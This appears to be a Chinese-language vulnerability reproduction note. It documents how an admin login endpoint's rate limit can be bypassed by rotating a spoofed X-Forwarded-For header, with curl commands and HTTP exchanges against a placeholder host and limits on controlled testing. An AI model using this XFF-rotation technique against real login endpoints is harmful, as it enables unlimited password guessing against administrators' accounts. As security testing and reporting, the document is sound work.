# 复现（零凭据，串行 ≥2s，直连）

## 前置
- 目标可达，无需任何凭据/Cookie/Authorization
- 必须 `curl --noproxy '*'` 直连（走平台代理会把出口统一成同一个 IP，直接得出「换 IP 无效」的假阴性）
- 限速响应头只在**源站直连**时可见；CDN/反代后面的 443 侧可能不暴露 `RateLimit-*`

## 0) 指纹与入口形态
```http
GET /api/health HTTP/1.1
Host: <HOST>:<PORT>
```
```http
HTTP/1.1 200 OK
{"success":true,"data":{"status":"ok","store":"mysql","version":"0.1.0"}}
```
⇒ 在产服务，后端 MySQL。

## 1) 基线：入口是单因子纯口令 + 限速策略
```http
POST /api/admin/login HTTP/1.1
Host: <HOST>:<PORT>
Content-Type: application/json

{"password":"zz_wrong_9f3a"}
```
```http
HTTP/1.1 401
RateLimit-Policy: 10;w=900
RateLimit-Limit: 10
RateLimit-Remaining: 9
RateLimit-Reset: 900

{"success":false,"message":"密码错误"}
```
- body 只有 `password`，无 username / captcha / totp
- 无 `Set-Cookie`，即纯口令比对、无会话前置
- 策略：900 秒窗口内 10 次

## 2) 核心判据：限速桶键 = 客户端可控的 X-Forwarded-For
同一源 IP，连发两条只改 XFF：
```bash
curl -sS --noproxy '*' -D - -X POST "http://<HOST>:<PORT>/api/admin/login" \
  -H 'Content-Type: application/json' -H 'X-Forwarded-For: 198.51.100.88' \
  -d '{"password":"zz_wrong_9f3a"}'
# → 401 / 42B，RateLimit-Remaining: 9，RateLimit-Reset: 900

curl -sS --noproxy '*' -D - -X POST "http://<HOST>:<PORT>/api/admin/login" \
  -H 'Content-Type: application/json' -H 'X-Forwarded-For: 198.51.100.99' \
  -d '{"password":"zz_wrong_9f3a"}'
# → 401 / 42B，RateLimit-Remaining: 9，RateLimit-Reset: 900
```
两次失败请求的 `Remaining` 都停在 9（未被扣减）、`Reset` 恒为满窗 900 ⇒ 计数桶按 XFF 值分桶。

## 3) 阴性对照（证明限制确实在保护该入口）
不带伪造头连续失败时 443 侧进入 `429`；说明该限制真实生效，只是键可被伪造。

## 4) 结论与利用面
每个新的 XFF 值 = 全新 10 发配额 ⇒ 可对该后台做**无限次在线口令尝试**，猜不中只是时间成本而非阻断。
受控验证纪律：≤50 次/入口、≤5 分钟、禁用字典强度验证；命中后立刻停手并留证。

## 失败常见原因
- 走了 mitm/企业代理 → 出口与 XFF 处理被改写，`RateLimit-*` 头看不到或分桶结论失真
- 打到 CDN 边缘而非源站 → 头被剥离，看起来「伪造无效」（假阴性）
- 目标在反代层已按真实连接 IP 限速（不是应用层桶）→ 本条不成立，需看响应头是否随 XFF 变化
- `Remaining` 从 9 递减而非重置 ⇒ 说明键不是 XFF（可能是 session/全局桶）